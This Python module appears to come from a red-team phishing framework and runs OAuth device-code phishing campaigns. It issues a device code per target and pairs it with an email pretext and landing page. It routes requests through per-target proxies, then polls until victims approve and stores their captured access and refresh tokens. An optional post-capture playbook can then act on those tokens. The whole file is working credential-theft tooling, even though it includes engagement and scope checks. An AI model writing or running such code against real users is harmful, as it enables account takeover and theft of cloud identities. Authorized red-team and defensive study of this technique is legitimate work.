"""Device-code campaign orchestration: start flows per target, poll for tokens."""
from __future__ import annotations

import json
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Any

from ..db import Store
from ..scope import Scope
from ..util import ScopeError, RateLimiter, log, redact_secret, resolve_egress_proxy
from .providers import OAuthError, Provider, await_device_token, make_provider, request_device_code


def provider_for_row(row: dict[str, Any], base_override: str = "") -> Provider:
    meta = {}
    try:
        meta = json.loads(row.get("meta") or "{}")
    except Exception:
        meta = {}
    return make_provider(row.get("provider") or "microsoft",
                         tenant=row.get("tenant") or "common",
                         domain=str(meta.get("domain") or ""),
                         base_url=base_override or str(meta.get("endpoint_base") or ""))


def _engagement(store: Store, scope: Scope) -> dict[str, Any]:
    eng = store.engagement(scope.engagement)
    if not eng:
        raise SystemExit(f"engagement '{scope.engagement}' is not registered; run engage-create first")
    return eng


def start_device_flows(store: Store, scope: Scope, campaign_name: str, *,
                       provider_name: str = "microsoft", client_id: str = "",
                       tenant: str = "common", okta_domain: str = "", endpoint_base: str = "",
                       scopes: list[str] | None = None, limit: int = 0,
                       client_secret: str = "", egress_template: str = "") -> dict[str, Any]:
    """Mint one device-code flow per campaign target and persist them pending.

    The operator then delivers each user_code/verification_uri (email pretext
    ``device-multifactor`` links to the landing device theme, which shows the
    code bound to that target token) and runs ``poll_device_flows``.
    """
    if not client_id:
        raise ScopeError("device-code flows require --client-id (a first-party preset or your registered app)")
    provider = make_provider(provider_name, tenant=tenant, domain=okta_domain, base_url=endpoint_base)
    from .providers import DEFAULT_SCOPES

    eff_scopes = list(scopes or []) or list(DEFAULT_SCOPES.get(f"{provider_name}-device") or []) \
        or list(DEFAULT_SCOPES["microsoft-device"])
    eng = _engagement(store, scope)
    camp = store.campaign(campaign_name, int(eng["id"]))
    if not camp:
        raise SystemExit(f"campaign '{campaign_name}' not found in engagement '{scope.engagement}'")
    targets = store.targets(int(camp["id"]))
    if limit:
        targets = targets[:limit]
    scope.check_recipient_count(len(targets))
    limiter = RateLimiter(scope.max_rate_per_minute)
    import time as _time

    flows = []
    for t in targets:
        wait = limiter.take()
        if wait:
            _time.sleep(wait)
        proxy_url, _sess = resolve_egress_proxy(egress_template, t)
        try:
            issued = request_device_code(provider, client_id, eff_scopes, proxies=proxy_url)
        except OAuthError as exc:
            log().warn("devicecode", f"flow start failed for {t['email']}: {exc}")
            flows.append({"email": t["email"], "token": t["token"], "status": "start_failed",
                          "detail": str(exc)})
            continue
        meta = {"interval": issued["interval"], "expires_in": issued["expires_in"],
                "domain": okta_domain, "endpoint_base": endpoint_base,
                "egress_proxy": proxy_url}
        rid = store.add_token_record(
            int(eng["id"]), provider.name, "device_pending",
            campaign_id=int(camp["id"]), person_id=int(t["person_id"]), target_token=t["token"],
            client_id=client_id, tenant=provider.tenant, scopes=" ".join(eff_scopes),
            status="pending", user_code=issued["user_code"], device_code=issued["device_code"],
            verification_uri=issued["verification_uri_complete"], meta=meta)
        store.add_capture(int(camp["id"]), "device_code_issued",
                          {"user_code": issued["user_code"],
                           "verification_uri": issued["verification_uri_complete"],
                           "expires_in": issued["expires_in"], "flow_id": rid},
                          token_=t["token"], person_id=int(t["person_id"]))
        flows.append({"flow_id": rid, "email": t["email"], "token": t["token"],
                      "user_code": issued["user_code"],
                      "verification_uri": issued["verification_uri_complete"],
                      "expires_in": issued["expires_in"], "status": "pending"})
    store.event("INFO", "devicecode", "device-code flows started",
                {"campaign": campaign_name, "flows": len(flows), "provider": provider.name},
                engagement_id=int(eng["id"]))
    return {"campaign": campaign_name, "provider": provider.name, "client_id": client_id,
            "scopes": eff_scopes, "flows": flows}


def _poll_one(store: Store, row: dict[str, Any], *, client_secret: str,
              timeout: float | None, endpoint_base: str) -> dict[str, Any]:
    meta = {}
    try:
        meta = json.loads(row.get("meta") or "{}")
    except Exception:
        pass
    interval = int(meta.get("interval") or 5)
    expires = int(meta.get("expires_in") or 900)
    proxy_url = str(meta.get("egress_proxy") or "")
    polls = {"n": 0}

    def on_poll(state: str, _payload: dict[str, Any]) -> None:
        polls["n"] += 1

    try:
        provider = provider_for_row(row, endpoint_base)
        token = await_device_token(provider, row.get("client_id") or "", row.get("device_code") or "",
                                   interval=interval, expires_in=expires,
                                   client_secret=client_secret, proxies=proxy_url,
                                   timeout=timeout, on_poll=on_poll)
    except OAuthError as exc:
        status = "denied" if exc.error == "authorization_declined" else \
            ("expired" if exc.error == "expired_token" else "error")
        store.update_token_record(int(row["id"]), status=status, device_code="")
        return {"flow_id": row["id"], "status": status, "detail": str(exc), "polls": polls["n"]}
    except Exception as exc:
        store.update_token_record(int(row["id"]), status="error", device_code="")
        return {"flow_id": int(row["id"]), "status": "error",
                "detail": f"{type(exc).__name__}: {exc}"[:300], "polls": polls["n"]}
    claims = token.pop("claims", {}) if isinstance(token, dict) else {}
    store.update_token_record(
        int(row["id"]), kind="device", status="complete",
        access_token=token.get("access_token", ""), refresh_token=token.get("refresh_token", ""),
        id_token=token.get("id_token", ""), token_type=token.get("token_type", "Bearer"),
        expires_at=token.get("expires_at"), scopes=token.get("scopes") or row.get("scopes", ""),
        device_code="",
        meta={**meta, "claims_email": claims.get("email") or claims.get("upn") or claims.get("unique_name", "")})
    if row.get("target_token"):
        store.mark_target(row["target_token"], "token_at")
    person = store.person(int(row["person_id"])) if row.get("person_id") else None
    if row.get("campaign_id"):
        store.add_capture(
            int(row["campaign_id"]), "oauth_token",
            {"provider": provider.name, "kind": "device", "flow_id": int(row["id"]),
             "scopes": token.get("scopes", ""), "expires_at": token.get("expires_at"),
             "access_token": token.get("access_token", ""),
             "refresh_token": token.get("refresh_token", ""),
             "id_token": token.get("id_token", ""),
             "claims_email": claims.get("email") or claims.get("upn") or ""},
            token_=row.get("target_token") or "", person_id=row.get("person_id"))
    store.event("INFO", "devicecode", "refresh/access tokens captured",
                {"flow_id": int(row["id"]), "email": (person or {}).get("email", ""),
                 "provider": provider.name, "access": redact_secret(token.get("access_token", ""))},
                engagement_id=int(row["engagement_id"]))
    log().info("devicecode", "device-code consent completed — tokens stored",
               flow=row["id"], email=(person or {}).get("email", ""))
    return {"flow_id": int(row["id"]), "status": "complete", "polls": polls["n"],
            "email": (person or {}).get("email", ""), "scopes": token.get("scopes", ""),
            "access": redact_secret(token.get("access_token", "")),
            "refresh": redact_secret(token.get("refresh_token", ""))}


def poll_device_flows(store: Store, scope: Scope, campaign_name: str, *,
                      client_secret: str = "", timeout: float | None = None,
                      endpoint_base: str = "", playbook: str = "",
                      playbook_authorization: str = "", playbook_live: bool = False,
                      max_workers: int = 8) -> dict[str, Any]:
    eng = _engagement(store, scope)
    camp = store.campaign(campaign_name, int(eng["id"]))
    if not camp:
        raise SystemExit(f"campaign '{campaign_name}' not found")
    pending = [r for r in store.tokens(int(eng["id"]), int(camp["id"]))
               if r.get("kind") == "device_pending" and r.get("status") == "pending"]
    results: list[dict[str, Any]] = []

    def run(row: dict[str, Any]) -> dict[str, Any]:
        return _poll_one(store, row, client_secret=client_secret,
                         timeout=timeout, endpoint_base=endpoint_base)

    if pending:
        workers = max(1, min(max_workers, len(pending)))
        if workers == 1 or len(pending) == 1:
            results = [run(r) for r in pending]
        else:
            with ThreadPoolExecutor(max_workers=workers) as pool:
                futs = {pool.submit(run, r): r for r in pending}
                for fut in as_completed(futs):
                    try:
                        results.append(fut.result())
                    except Exception as exc:
                        results.append({"flow_id": futs[fut]["id"], "status": "error", "detail": str(exc)})
    # Optional immediate post-capture playbook per completed flow.
    playbook_runs = []
    if playbook:
        from .postcapture import load_playbook, run_playbook

        spec = load_playbook(playbook)
        for res in results:
            if res.get("status") != "complete":
                continue
            row = store.token_record(int(res["flow_id"]))
            if not row:
                continue
            playbook_runs.append(run_playbook(store, scope, row, spec,
                                              authorization=playbook_authorization,
                                              live=playbook_live))
    results.sort(key=lambda r: r.get("flow_id") or 0)
    return {"campaign": campaign_name, "pending_polled": len(pending),
            "results": results,
            "completed": sum(1 for r in results if r.get("status") == "complete"),
            "playbook_runs": playbook_runs}
